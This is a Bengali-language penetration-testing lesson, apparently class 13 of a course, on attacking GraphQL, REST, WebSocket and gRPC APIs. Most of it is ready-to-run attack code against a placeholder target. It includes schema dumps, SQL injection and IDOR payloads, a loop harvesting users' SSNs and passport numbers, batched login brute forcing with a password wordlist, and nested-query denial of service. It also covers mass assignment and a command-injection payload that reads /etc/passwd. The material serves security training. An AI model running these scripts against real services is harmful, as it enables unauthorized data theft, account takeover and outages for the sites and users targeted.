# ক্লাস ১৩: GraphQL ও Modern API Attack Techniques 🔗

> **লেভেল:** Master | **প্রয়োজনীয় জ্ঙান:** REST API basics, HTTP, JSON

---

## 🎯 এই ক্লাসে যা শিখবেন

- GraphQL architecture ও attack surface
- Introspection দিয়ে schema discovery
- GraphQL injection (SQLi, IDOR)
- Batching attacks ও rate limit bypass
- REST API security testing
- gRPC ও WebSocket attacks

---

## ১. GraphQL কী এবং কেন Target?

```
REST API:
GET /users/1          → user 1 data
GET /users/1/posts    → user 1 posts

GraphQL (Single endpoint):
POST /graphql  → যেকোনো query!

{
  user(id: 1) {
    name
    email
    posts { title }
    privateData { ssn phone }  ← hidden field expose!
  }
}

Why GraphQL is interesting for hackers:
├── Single endpoint: /graphql
├── Introspection: full schema leak
├── IDOR: ID manipulation সহজ
├── Nested queries: DoS possible
├── Batching: brute force / rate limit bypass
└── Injection: just like SQL injection but in GraphQL
```

---

## ২. Reconnaissance — Introspection

```bash
# Introspection Query — সব schema information বের করুন

curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{
    "query": "{__schema { types { name } }}"
  }'

# Full schema dump:
INTROSPECTION_QUERY='{
  __schema {
    queryType { name }
    mutationType { name }
    types {
      name
      kind
      fields {
        name
        type { name kind ofType { name kind } }
        args { name type { name kind } }
      }
    }
  }
}'

curl -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d "{\"query\": \"$INTROSPECTION_QUERY\"}"

# Automated tools:
# graphw00f — fingerprint GraphQL engine
pip3 install graphw00f
graphw00f -d -f -t https://target.com/graphql

# InQL (Burp Extension) — schema visualize ও attack
```

---

## ৩. GraphQL Injection

```graphql
# SQL Injection via GraphQL argument:
{
  user(id: "1 OR 1=1--") {
    name
    email
  }
}

# Blind SQLi:
{
  user(id: "1 AND SLEEP(5)--") {
    name
  }
}

# IDOR — ID manipulation:
{
  user(id: 2) {
    # আপনার id 1, কিন্তু 2 access করছেন!
    email
    creditCard {
      number
      cvv
    }
  }
}
```

```python
# Automated GraphQL injection testing:
import requests, json

TARGET = "https://target.com/graphql"

def gql_query(query, variables=None):
    payload = {"query": query}
    if variables:
        payload["variables"] = variables
    r = requests.post(TARGET, json=payload,
                      headers={"Authorization": "Bearer TOKEN"})
    return r.json()

# IDOR test — সব user ID তে access করুন:
for user_id in range(1, 1000):
    result = gql_query(f"""
    {{
      user(id: {user_id}) {{
        id name email
        privateData {{ ssn passportNumber }}
      }}
    }}
    """)
    if "data" in result and result["data"]["user"]:
        print(f"[+] User {user_id}: {result['data']['user']}")
```

---

## ৪. Batching Attack — Rate Limit Bypass

```python
# GraphQL Batching: একটি request এ multiple queries!
# Rate limit সাধারণত request count বাস্তবায়ন করে, query count নয়

# Brute force password via batching:
BATCH_PAYLOAD = []
passwords = open("/usr/share/wordlists/rockyou.txt").readlines()[:100]

for i, password in enumerate(passwords):
    BATCH_PAYLOAD.append({
        "query": f"""
        mutation {{
          login_{i}: login(username: "admin", password: "{password.strip()}") {{
            token
            success
          }}
        }}
        """
    })

# 1 HTTP request এ 100টি login try!
r = requests.post(TARGET, json=BATCH_PAYLOAD)
for i, response in enumerate(r.json()):
    if response.get("data", {}).get(f"login_{i}", {}).get("success"):
        print(f"[+] Password found: {passwords[i].strip()}")
```

---

## ৫. GraphQL DoS

```graphql
# Nested query DoS (N+1 problem):
{
  users {
    posts {
      comments {
        author {
          posts {
            comments {
              author {
                posts { title }  # ← infinite nesting!
              }
            }
          }
        }
      }
    }
  }
}
# → Database query explosion → server crash!

# Field duplication:
{
  a: user(id: 1) { name }
  b: user(id: 1) { name }
  # ... 10,000 times!
}

# Test করুন (নিজের lab এ!):
python3 -c "
import requests
query = '{ ' + ' '.join([f'u{i}: user(id: 1) {{ name }}' for i in range(1000)]) + ' }'
r = requests.post('http://localhost/graphql', json={'query': query})
print(r.status_code, r.elapsed.total_seconds())
"
```

---

## ৬. REST API Advanced Testing

```python
# ─── API Version Bypass ──────────────────────────────────
# /api/v2/users → protected
# /api/v1/users → পুরনো, unprotected!

versions = ["v1", "v2", "v3", "v4", "beta", "internal"]
endpoints = ["/users", "/admin", "/config", "/secrets"]

for v in versions:
    for ep in endpoints:
        url = f"https://target.com/api/{v}{ep}"
        r = requests.get(url, headers={"Authorization": "Bearer TOKEN"})
        if r.status_code == 200:
            print(f"[+] {url} → {r.status_code} ({len(r.text)} bytes)")

# ─── Parameter Pollution ─────────────────────────────────
# GET /users?role=user&role=admin
# সার্ভার কোনটা নেবে? যদি শেষেরটা নেয় → admin!
requests.get(url, params=[("role", "user"), ("role", "admin")])

# ─── Mass Assignment ─────────────────────────────────────
# POST body তে extra parameter:
requests.post("/api/users/register", json={
    "username": "hacker",
    "password": "pass123",
    "role": "admin",        # ← extra! server accept করলে admin!
    "is_verified": True,
    "credit_balance": 99999
})

# ─── HTTP Method Override ─────────────────────────────────
# PUT/DELETE blocked? Override করুন:
requests.post("/api/users/1", headers={
    "X-HTTP-Method-Override": "DELETE"
})
```

---

## ৭. WebSocket Security Testing

```python
# WebSocket hijacking ও injection
import websocket
import json

def test_websocket(url, token):
    ws = websocket.WebSocket()
    ws.connect(url, header={"Cookie": f"session={token}"})

    # ─── Message Injection ─────────────────────────────
    ws.send(json.dumps({
        "action": "subscribe",
        "channel": "admin_alerts",  # unauthorized channel!
    }))
    result = ws.recv()
    print(f"Response: {result}")

    # ─── IDOR via WebSocket ────────────────────────────
    ws.send(json.dumps({
        "action": "get_user_data",
        "user_id": 1  # victim's user ID
    }))

    # ─── Command Injection ────────────────────────────
    ws.send(json.dumps({
        "action": "exec_report",
        "filename": "report; cat /etc/passwd"  # if not sanitized!
    }))
    print(ws.recv())
    ws.close()

test_websocket("wss://target.com/ws", "your_session_token")
```

---

## ৮. gRPC Security Testing

```bash
# gRPC = Google's RPC framework (Protocol Buffers)
# Application layer হলেও টেস্ট করা যায়

# ─── Tools ───────────────────────────────────────────────
# grpcurl — curl for gRPC
# grpc-client-cli
# Burp Suite — gRPC support (extension)

# ─── Service Discovery ────────────────────────────────────
# Server reflection enable থাকলে:
grpcurl -plaintext target.com:50051 list
grpcurl -plaintext target.com:50051 describe UserService

# ─── Method Call ─────────────────────────────────────────
grpcurl -plaintext -d '{"user_id": 1}' \
  target.com:50051 UserService/GetUser

# ─── Injection Testing ────────────────────────────────────
grpcurl -plaintext -d '{"user_id": "1 OR 1=1"}' \
  target.com:50051 UserService/GetUser
```

---

## ✅ চেকলিস্ট

- [ ] GraphQL introspection query চালাতে পারি
- [ ] GraphQL IDOR exploit করেছি
- [ ] Batching attack দিয়ে brute force করেছি
- [ ] REST API version bypass করেছি
- [ ] Mass assignment vulnerability পেয়েছি
- [ ] WebSocket testing করেছি
- [ ] graphw00f দিয়ে target fingerprint করেছি
- [ ] InQL Burp extension ব্যবহার করেছি

---

[⬅️ Class 12: OAuth & JWT](class-12.md) | [🏠 হোম](README.md) | [➡️ Class 14: Advanced SQL Injection](class-14.md)
